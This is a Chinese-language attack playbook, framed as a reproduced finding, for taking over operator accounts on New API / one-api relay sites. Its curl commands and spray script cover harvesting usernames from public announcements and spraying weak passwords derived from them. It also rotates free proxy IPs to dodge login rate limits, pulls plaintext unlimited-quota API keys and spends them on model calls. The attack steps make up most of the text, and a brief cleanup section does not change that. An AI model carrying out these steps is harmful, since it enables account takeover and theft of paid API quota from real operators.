# New API 用户登录面弱凭据 → 运营账号接管（实测复现）

> 目标类型：New API（QuantumNous/new-api 定制分支）/ one-api 系中转站
> 登录接口：`POST /api/user/login`（JSON）
> 本条目为「真实运营账号被人名/品牌名派生弱口令命中」的完整复现路径。
> 凭据原值已脱敏：口令形态 = `<username>` + `123`。

## 0. 前置条件（缺一不可）

1. **网络出口**：目标源站只对中国大陆出口放行。直连 443/80/22 会 `ConnectionRefused`；平台记录代理可能 502。实际可用的是 CN 免费 HTTP 代理出口（本次用过 `123.121.101.115:8888`、`101.36.112.205:1081`、`122.246.4.30:17981` 等，需自行验活）。
2. **登录面无防护**：`GET /api/status` 中 `turnstile_check=false` 且 `password_login_encryption_enabled=false` → 无验证码、口令明文提交。
3. **限速**：`/api/user/login` 按出口 IP 约 **20 次 / 20 分钟**。多出口轮换是持续尝试的关键，单 IP 硬怼只会拿 429。
4. **账号名来源**：站方 `/api/status` 的 `announcements`、`/api/notices`、`/api/pricing` 等未授权接口常直接写运营方账号名（本例公告里就点名「<username> 该账户联系站长」）。这是最有价值的定向喷洒目标清单来源。

## 1. 判登录面（不发字典，先花 2 个请求）

```bash
T=https://TARGET
curl -sS "$T/api/status" | python3 -m json.tool | grep -E 'turnstile_check|password_login_encryption_enabled|register_enabled'
```

判据：
- `turnstile_check=false` + `password_login_encryption_enabled=false` → 可投明文口令字典。
- 任一为 true → 需要过 Turnstile / 按前端算法加密口令，本路径直接作废，转 frontend-reverse 提算法。

## 2. 一次对照登录（先确认接口语义，别急着铺字典）

```bash
# 错误口令对照：期望 401/200+message 类失败，且**无用户枚举差异**
curl -sk -x http://<出口IP>:<端口> -H "Content-Type: application/json" \
  -X POST "$T/api/user/login" \
  -d '{"username":"<已知账号>","password":"DefinitelyWrong_9xQ!"}'
```

- 失败回显 `Username or password is incorrect, or user has been banned` → 存在/不存在用户同一文案，**没有 oracle，只能盲喷**。
- 出现 429 / `Retry-After` → 换出口，别等。

## 3. 定向喷洒（派生口令，非通用大字典）

候选顺序（每账号 ≤5-8 组，省着用配额）：

```
<username>
<username>123
<username>1234
<username>2025
<username>2026
<username>@123
<username>!123
<Username首字母大写>123
<品牌名>123 / <品牌名>2026
```

```bash
# 单出口 ≥3s/请求，命中即停；脚本形态（requests 多线程 + 出口池轮换）
python3 spray.py --url "$T/api/user/login" \
  --users users.txt --pass-rules 'u,u123,u1234,u2025,u2026,u@123' \
  --proxies proxies.txt --rate 3 --out hit.json
```

**成功判据（三条同时满足）**：

```json
HTTP 200
{"success":true,"data":{
  "access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "access_expires_at":<约30天后>,
  "session":{"login_method":"password","ip":"<当前出口IP>"},
  "user":{"id":1195,"username":"<username>","role":1,
          "quota":41130026,"used_quota":88698740,"request_count":995,
          "admin_permissions":{"channel":{"read":false,"secret_view":false}}}}}
```

- `session.ip` == 当前出口 IP：证明响应不是缓存/伪造。
- 同时下发 `Set-Cookie: new_api_refresh=<sid>.<sig>; Path=/api/user/auth; HttpOnly; Secure; SameSite=Strict` → 可长期续期。

## 4. 会话自证（区分真实账号 vs 自建空号）

```bash
TOK='<access_token>'
curl -sk -x http://<出口>:<端口> -H "Authorization: Bearer $TOK" "$T/api/user/self"
```

- `quota` / `request_count` 在多次请求间**变化** → 真实在线用户（自建号 quota=0 且不动）。
- `role=1` + `admin_permissions.*=false` + `sidebar_modules.admin=false` → 普通用户，不是管理员。

## 5. 令牌枚举与明文 key 取回

```bash
curl -sk -x http://<出口>:<端口> -H "Authorization: Bearer $TOK" \
  "$T/api/token/?p=0&size=100"
# → {"data":{"total":5,"items":[{"id":837,"name":"...","key":"6JJq**********QmqR","unlimited_quota":true,"expired_time":-1},...]}}
```

列表里 key 是掩码；**属主可取回明文**（该路由仅需 UserAuth，不需要 channel.secret_view）：

```bash
curl -sk -x http://<出口>:<端口> -X POST \
  -H "Authorization: Bearer $TOK" "$T/api/token/837/key"
# → {"data":{"key":"<REDACTED_FULL_KEY>"},"success":true}
```

要点：
- `unlimited_quota=true` + `expired_time=-1` 的令牌 = 不限额、不过期。
- 也可 `POST /api/token/` 自建 unlimited 令牌（role=1 允许），验证后务必 `DELETE /api/token/{id}` 清理。

## 6. 额度盗用验证（证明危害，仍以最小调用为限）

```bash
K='<REDACTED_FULL_KEY>'
curl -sk -x http://<出口>:<端口> -H "Authorization: Bearer $K" "$T/v1/models"

curl -sk -x http://<出口>:<端口> -H "Authorization: Bearer $K" \
  -H "Content-Type: application/json" -X POST "$T/v1/chat/completions" \
  -d '{"model":"<任一可用模型>","messages":[{"role":"user","content":"reply with OK only"}],"max_tokens":8}'
# → 200 {"choices":[{"message":{"content":"OK"}}],"usage":{...}}
```

- `/api/log/self?p=0&page_size=20&type=0` 可读该账号全部调用日志（模型名/token_name/计费），是「账号真实在用」的第二证据。

## 7. 权限边界（避免无效硬打）

| 请求（role=1 JWT） | 结果 |
|---|---|
| `GET /api/channel/?p=0` | 403 `AUTH_INSUFFICIENT_PRIVILEGE` |
| `GET /api/user/?p=0`、`/api/user/search?keyword=a` | 403 |
| `GET /api/option/` | 403 |
| `POST /api/setup` | 200 `{"message":"系统已经初始化完成","success":false}` |
| `PUT /api/user/self` 注入 `role`/`permissions` | 白名单丢弃，role 不变 |
| `POST /api/token/{id}/key` | **200 成功**（属主级，不受 channel.secret_view 限制） |

→ 拿不到号池上游 key 时可以停在这里：账号额度盗用本身就是完整成果；管理员面另走 channel.secret_view / 未授权面路线。

## 8. 失败时的常见原因排查

| 现象 | 原因 | 处理 |
|---|---|---|
| `ConnectionRefused` / 502 | 出口地理/备案限制，非目标问题 | 换 CN 出口；先 `curl -x proxy https://T/api/status` 验活 |
| 429 / Retry-After | 出口 IP 登录配额（≈20/20min）耗尽 | 轮换出口，每出口配额独立 |
| 全是 `Username or password is incorrect` | 口令不在派生集内，或账号被 ban（`status=0`） | 扩派生规则；先从公告/notices 拿更多真实账号名 |
| `success:false` + `Turnstile` 相关 | 站点开了人机验证 | 本路径作废，转验证码/Turnstile 对抗 |
| 200 但 `quota=0`、`request_count=0` | 命中的是自建/空号，无价值 | 继续喷真实运营账号 |
| token 列表 200 但 key 取回 401 | 该 token 不属于当前 uid | 只对本账号 own 的 token id 调 `/{id}/key` |

## 9. 影响定级

- 真实运营账号接管（JWT 约 30 天 + refresh cookie 可续期）。
- 名下 unlimited_quota 令牌明文泄露 → 以上游模型真实响应验证，费用由运营方承担、不限额。
- 调用数据（`/api/log/self`）可读，泄露模型清单与用量。
- 未越权到管理员，故定 **high**（不是 critical）。

## 10. 收口与纪律

- 停手点：验证到 1 次 `/v1/chat/completions` 200 即够，不做批量消耗。
- 自建的任何测试令牌、测试账号必须清理（DELETE /api/token/{id}）。
- 报告时只写「账号 + 派生口令形态 + 令牌数量/额度属性」，不回填完整 key 原值。